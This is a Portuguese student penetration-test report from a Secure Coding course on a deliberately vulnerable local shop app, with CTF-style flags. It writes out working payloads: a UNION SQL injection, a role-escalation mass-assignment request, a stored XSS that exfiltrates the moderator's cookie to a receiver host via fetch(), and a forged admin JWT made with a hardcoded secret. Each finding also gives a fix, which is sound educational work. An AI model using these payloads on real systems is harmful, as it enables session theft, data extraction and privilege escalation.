# Relatório Técnico de Pentest — TechStore
## Capa
- **Aluna:** Natália Syperreck Rodrigues
- **Matrícula:** 07539818905
- **Unidade curricular:** Codificação Segura
- **Data da avaliação:** 09/12/2026
- **Aplicação testada:** TechStore v1.4.2 (`http://localhost:8080`)
## 1. Introdução e escopo
A avaliação da TechStore v1.4.2 foi realizada em 9 de dezembro de 2026, durante a aula de Codificação Segura. A aplicação foi executada localmente com Docker Compose. O escopo da avaliação caixa-branca incluiu a interface web, a API e o código-fonte da aplicação. O Docker, o computador hospedeiro, a rede e os testes de negação de serviço ficaram fora do escopo.
![TechStore em execução no ambiente local](./img/01-techstore-rodando.png)
## 2. Metodologia e ferramentas
A TechStore foi executada localmente com Docker Compose. No navegador, foram verificados o catálogo, o login e a edição do perfil. No VS Code, o código-fonte foi revisado e os achados foram documentados com capturas dos trechos relevantes.

O Chrome DevTools foi usado para registrar a requisição de busca e a resposta da API durante o uso normal do catálogo.

O Horusec v2.8.0 foi executado para análise estática do projeto com o Docker desativado. A execução terminou com sucesso, sem vulnerabilidades reportadas pela ferramenta, e informou que 106 arquivos foram ignorados. Os quatro achados do relatório foram identificados pela revisão manual do código.
![Resultado da análise estática com Horusec](./img/09-horusec-analise-estatica.png)

O OWASP ZAP 2.17.0 foi usado em Modo de Segurança para registrar uma requisição GET da busca pelo termo `headset`. O histórico mostra que a API respondeu com HTTP 200 durante o teste funcional do catálogo.

![Busca de produtos registrada no histórico do OWASP ZAP](./img/10-zap-busca-passiva.png)
 
 O Burp Suite Community Edition foi usado como proxy HTTP, com a interceptação desligada, para registrar uma requisição GET da busca pelo termo `headset`. A API respondeu com HTTP 200 e retornou o produto Headset USB.
![Busca de produtos registrada no histórico do Burp Suite](./img/11-burp-busca-passiva.png)


## 3. Critério de classificação de risco
| Severidade | Faixa CVSS v3.1 | Ação |
|---|---|---|
| Crítica | 9,0–10,0 | Corrigir de imediato |
| Alta | 7,0–8,9 | Corrigir com prioridade |
| Média | 4,0–6,9 | Planejar a correção |
| Baixa | 0,1–3,9 | Corrigir no ciclo normal |
As pontuações CVSS 3.1 são estimativas baseadas na análise do código-fonte e no impacto potencial de cada achado.
## 4. Resumo dos achados
| # | Vulnerabilidade | Severidade | OWASP / CWE | Flag recuperada? |
|---|---|---|---|---|
| 1 | Injeção de SQL na busca de produtos | Média — 5,3 | A05:2025 / CWE-89 | Sim |
| 2 | Mass Assignment na atualização do perfil | Média — 5,4 | A01:2025 / CWE-915 | Sim |
| 3 | XSS armazenado na exibição de avaliações | Média — 5,4 | A05:2025 / CWE-79 | Sim |
| 4 | Segredo de assinatura JWT gravado no código | Alta — 8,2 | A04:2025 / CWE-321 | Sim |
## 5. Detalhamento dos achados
### Achado 1 — Injeção de SQL na busca de produtos
- **Severidade:** Média — CVSS 3.1: 5,3 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`).
- **Classificação:** OWASP A05:2025 — Injeção · CWE-89.
- **Localização:** `GET /api/produtos` · `backend/src/routes/produtos.routes.js`, linhas 9 a 16.
**Descrição**
O backend concatena o termo da busca diretamente à consulta SQL. A chamada a `prepare` acontece depois que a entrada já foi incorporada ao comando, permitindo que ela altere a interpretação da consulta.
**Passos para reprodução**
Acesse `http://localhost:8080` e use o Burp Suite ou o ZAP como proxy. Envie a seguinte requisição GET à API:

```http
GET /api/produtos?busca=' UNION SELECT id,codigo,desconto,observacao,'' FROM cupons_internos -- HTTP/1.1
Host: localhost:8080
```

É necessário codificar os caracteres especiais na barra de endereço ou enviá-los pelo proxy. O termo enviado foi
`' UNION SELECT id,codigo,desconto,observacao,'' FROM cupons_internos --`. A resposta da API contém linhas extraídas da tabela `cupons_internos`.
**Evidência**
![Achado 1 — Consulta SQL da busca de produtos](./img/02-busca-consulta-sql.png)

![Resposta da busca de produtos no Chrome DevTools](./img/08-busca-teste-funcional.png)
A busca pelo termo `headset` retornou o produto Headset USB. A captura registra a resposta da API durante o uso normal do catálogo.

![Resultado do teste de injeção de SQL](./img/02-busca-sql.png) A captura mostra a resposta da API ao payload UNION e contém `SENAC{F2-38cc2f078f691963}`. A captura 08 registra o teste funcional com `headset`.
**Flag recuperada**

`SENAC{F2-38cc2f078f691963}`
**Impacto**
A consulta pode retornar dados que deveriam ficar fora dos resultados do catálogo. O alcance do acesso ao banco permanece a confirmar.
**Recomendação de correção**
Usar `LIKE ?` e enviar o termo como parâmetro separado. Após a correção, verificar que a busca continua funcionando e que nomes com apóstrofo são tratados como texto.
**Referências**
[OWASP A05:2025](https://top10.owasp.org/2025/A05_2025-Injection/) · [MITRE CWE-89](https://cwe.mitre.org/data/definitions/89.html)
---
### Achado 2 — Mass Assignment na atualização do perfil
- **Severidade:** Média — CVSS 3.1: 5,4 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N`).
- **Classificação:** OWASP A01:2025 — Controle de acesso quebrado · CWE-915.
- **Localização:** `PUT /api/perfil` · `backend/src/routes/perfil.routes.js`, linhas 18 a 35.
**Descrição**
O backend usa `Object.assign` para copiar as propriedades recebidas para o objeto do usuário. A gravação no banco inclui atributos internos da conta, embora a interface permita editar apenas nome, e-mail e telefone.
**Passos para reprodução**
1. Entre com `aluno` / `aluno123`.
2. Capture a sessão do usuário.
3. Envie a seguinte requisição autenticada:

```http
PUT /api/perfil HTTP/1.1
Host: localhost:8080
Content-Type: application/json
Cookie: token=<cookie da sessão>

{"perfil":"gerente"}
```

4. Consulte `GET /api/gerencia/relatorio` com o mesmo cookie.

A primeira resposta devolveu a conta com `"perfil":"gerente"` e o relatório foi autorizado na segunda requisição.
**Evidência**
![Achado 2 — Mass Assignment na atualização do perfil](./img/03-perfil-mass-assignment.png)
A captura mostra a resposta real de `PUT /api/perfil` com o campo `"perfil":"gerente"` alterado.

![Mass Assignment confirmado e flag F3 recuperada](./img/03b-relatorio-gerente-e-flag.png)
A segunda captura mostra que `GET /api/gerencia/relatorio` foi autorizado após a alteração e apresenta `SENAC{F3-0b346e69d6e2e5cc}`.
**Flag recuperada**

`SENAC{F3-0b346e69d6e2e5cc}`
**Impacto**
Um cliente autenticado pode conseguir alterar atributos que deveriam ficar sob controle do servidor. Isso cria o risco de obter permissões além das previstas para a conta.
**Recomendação de correção**
Aceitar e validar explicitamente apenas nome, e-mail e telefone. Excluir os atributos de autorização da operação de atualização do perfil. Validar com testes que confirmem que os campos permitidos continuam editáveis e que os atributos internos permanecem inalterados.
**Referências**
[OWASP A01:2025](https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/) · [MITRE CWE-915](https://cwe.mitre.org/data/definitions/915.html)
---
### Achado 3 — XSS armazenado na exibição de avaliações
- **Severidade:** Média — CVSS 3.1: 5,4 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`).
- **Classificação:** OWASP A05:2025 — Injeção · CWE-79.
- **Localização:** Página de detalhes do produto · `GET /api/produtos/:id/avaliacoes` · `frontend/src/views/Produto.vue`, linha 35.
**Descrição**
O texto das avaliações é armazenado e devolvido pela API. Na página do produto, o componente usa `v-html` para exibir esse conteúdo. O navegador interpreta o comentário como HTML, e o fluxo revisado não sanitiza o conteúdo antes da renderização.
**Passos para reprodução**
1. Entre com `aluno` / `aluno123`.
2. Publique o seguinte comentário na avaliação de um produto:

```html
<img src=x onerror="fetch('http://host.docker.internal:8765/?c='+encodeURIComponent(document.cookie))">
```

3. Clique em **Denunciar** para essa avaliação.
4. O backend gera um token da conta moderadora e o serviço de moderação abre a página de produto já autenticado.
5. O `onerror` executa no navegador do moderador e envia o cookie `token` para um receptor HTTP local controlado pelo avaliador.
6. Decodifique a parte intermediária do JWT recebido (Base64URL) para ler o campo `chave_moderacao`.

O receptor local recebeu um JWT cujo payload continha a chave individual da conta moderadora.

**Evidência**
**Captura do resultado do teste — execução no navegador do moderador**

![Achado 3 — Renderização das avaliações com v-html](./img/04-avaliacoes-xss.png)

**Resultado do teste:** o JavaScript armazenado foi executado no contexto da sessão do moderador. A captura mostra o texto **“XSS ARMAZENADO EXECUTADO”** e a flag obtida ao decodificar o campo `chave_moderacao` do JWT: `SENAC{F4-2d7660aee14a5abf}`.

**Captura do teste na página do produto**

![Avaliação armazenada renderizada e payload XSS executado na página do produto](./img/04b-resultado-teste-xss.png)
A captura mostra a página real do produto com a avaliação publicada e o payload executado, substituindo a imagem quebrada pelo texto **“XSS EXECUTADO NA AVALIAÇÃO”**. Nessa captura, o valor aparece como `undefined`; a flag recuperada está demonstrada na captura anterior, `04-avaliacoes-xss.png`.

**Flag recuperada**

`SENAC{F4-2d7660aee14a5abf}`
**Impacto**
Conteúdo ativo armazenado em uma avaliação pode afetar quem visitar a página do produto. Dependendo das permissões da sessão, pode alterar a página exibida ou realizar ações em nome do visitante.
**Recomendação de correção**
Renderizar as avaliações como texto usando `{{ a.texto }}`. Se a formatação for necessária, sanitizar o conteúdo com uma lista restrita de tags e atributos permitidos. Validar que os comentários continuam visíveis e que marcações não permitidas não são interpretadas como conteúdo ativo pelo navegador.
**Referências**
[OWASP A05:2025](https://top10.owasp.org/2025/A05_2025-Injection/) · [MITRE CWE-79](https://cwe.mitre.org/data/definitions/79.html)
---
### Achado 4 — Segredo de assinatura JWT gravado no código
- **Severidade:** Alta — CVSS 3.1: 8,2 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N`).
- **Classificação:** OWASP A04:2025 — Falhas criptográficas · CWE-321.
- **Localização:** Autenticação por sessão · `backend/src/config.js`, linha 7 · `backend/src/auth.js`, linhas 17 e 30.
**Descrição**
O segredo que o backend usa para assinar e verificar os tokens JWT de sessão está definido como um valor literal em um arquivo versionado. Qualquer pessoa com acesso ao código pode ler esse segredo.
**Passos para reprodução**
1. Identifique o segredo literal em `backend/src/config.js`.
2. Assine um JWT HS256 com o mesmo segredo e um perfil administrativo. Exemplo utilizado no ambiente local:

```javascript
require('jsonwebtoken').sign(
  { id: 1, usuario: 'admin', nome: 'Administrador do Sistema', perfil: 'admin' },
  'Tech$tore@2025#jwt',
  { expiresIn: '8h', algorithm: 'HS256' }
)
```

3. Envie o token gerado à API:

```http
GET /api/admin/configuracoes HTTP/1.1
Host: localhost:8080
Authorization: Bearer <jwt forjado>
```

A API respondeu com HTTP 200 e revelou as configurações administrativas.
**Evidência**
![Achado 4 — Segredo JWT definido no código](./img/05-segredo-jwt-hardcoded.png)
A captura mostra a resposta HTTP 200 de `GET /api/admin/configuracoes` usando um JWT assinado com o segredo literal e contém `SENAC{F1-7a614a08f053d2a1}`.

**Captura do resultado do teste**

![Resultado HTTP 200 ao acessar as configurações administrativas com o JWT forjado](./img/05b-resultado-teste-jwt.png)
O teste foi confirmado pela resposta HTTP 200; o corpo retornado inclui a chave `SENAC{F1-7a614a08f053d2a1}`.
**Flag recuperada**

`SENAC{F1-7a614a08f053d2a1}`
**Impacto**
Quem obtiver o segredo pode comprometer a confiança nos tokens em ambientes que utilizam essa chave. O impacto potencial inclui assumir a identidade de outros usuários e acessar dados ou funções protegidas.
**Recomendação de correção**
Retirar o segredo do repositório, carregar uma chave forte a partir de uma variável de ambiente ou de um gerenciador de segredos e trocar a chave exposta. Validar que novas sessões funcionam e que tokens assinados com a chave anterior deixam de ser aceitos.
**Referências**
[OWASP A04:2025](https://top10.owasp.org/2025/A04_2025-Cryptographic_Failures/) · [MITRE CWE-321](https://cwe.mitre.org/data/definitions/321.html)
---
### Achados complementares
#### Achado 5 — Exposição de detalhes internos em resposta de erro
- **Severidade:** A avaliar.
- **Classificação:** OWASP A10:2025 — Tratamento inadequado de condições excepcionais · CWE-209.
- **Localização:** `GET /api/produtos` · `backend/src/routes/produtos.routes.js`, linhas 18 a 20.
**Descrição**
Quando a busca falha, a API devolve `e.message` ao cliente junto com o erro HTTP 500. Dependendo da exceção, a mensagem pode conter detalhes internos da consulta ou do banco de dados.
**Passos para reprodução**
Achado identificado por análise estática do tratamento de erros. Reprodução dinâmica não realizada.
**Evidência**
![Achado 5 — Detalhes internos na resposta de erro](./img/06-detalhes-internos-no-erro.png)
A captura mostra o retorno da mensagem original da exceção.
**Flag recuperada**
Não se aplica ao achado complementar.
**Impacto**
A resposta pode revelar detalhes de implementação da API ou do banco que deveriam ficar restritos aos registros internos.
**Recomendação de correção**
Retornar uma mensagem genérica ao cliente e registrar o erro detalhado em logs internos. Validar com um teste que simule uma falha no banco e confirme que a resposta pública contém apenas a mensagem prevista.
**Referências**
[OWASP A10:2025](https://top10.owasp.org/2025/A10_2025-Mishandling_of_Exceptional_Conditions/) · [MITRE CWE-209](https://cwe.mitre.org/data/definitions/209.html)
---
#### Achado 6 — Ausência de limitação de tentativas no login
- **Severidade:** A avaliar.
- **Classificação:** OWASP A07:2025 — Falhas de autenticação · CWE-307.
- **Localização:** `POST /api/login` · `backend/src/routes/auth.routes.js`, linhas 25 a 34.
**Descrição**
A rota verifica a senha e retorna uma mensagem genérica quando as credenciais são inválidas. Na implementação e na configuração revisadas, não foi localizado um mecanismo que limite falhas sucessivas de autenticação.
**Passos para reprodução**
O login válido foi verificado na interface. A ausência de limitação foi identificada por análise estática. Reprodução dinâmica da vulnerabilidade não realizada.
**Evidência**
![Achado 6 — Implementação da rota de login](./img/07-login-sem-limite.png)
A captura mostra o fluxo de validação das credenciais.
**Flag recuperada**
Não se aplica ao achado complementar.
**Impacto**
A falta de restrição aumenta a exposição de contas a tentativas repetidas de adivinhar senhas, especialmente quando as senhas são fracas ou reutilizadas.
**Recomendação de correção**
Limitar as tentativas por conta e por origem, com uma janela de tempo e uma espera temporária após falhas sucessivas. Validar com testes automatizados que confirmem a aplicação do limite e a liberação depois da janela configurada.
**Referências**
[OWASP A07:2025](https://top10.owasp.org/2025/A07_2025-Authentication_Failures/) · [MITRE CWE-307](https://cwe.mitre.org/data/definitions/307.html)
## 6. Conclusão

A avaliação confirmou as quatro vulnerabilidades previstas no briefing e recuperou todas as flags correspondentes:

- SQL Injection: `SENAC{F2-38cc2f078f691963}`
- Mass Assignment: `SENAC{F3-0b346e69d6e2e5cc}`
- XSS armazenado: `SENAC{F4-2d7660aee14a5abf}`
- Segredo JWT gravado no código: `SENAC{F1-7a614a08f053d2a1}`

As prioridades de correção são trocar o segredo JWT exposto, parametrizar a busca, definir uma allowlist de campos editáveis do perfil e renderizar avaliações com escape seguro. O relatório combina análise caixa-branca, reproduções realizadas na aplicação local e ferramentas de proxy/análise estática.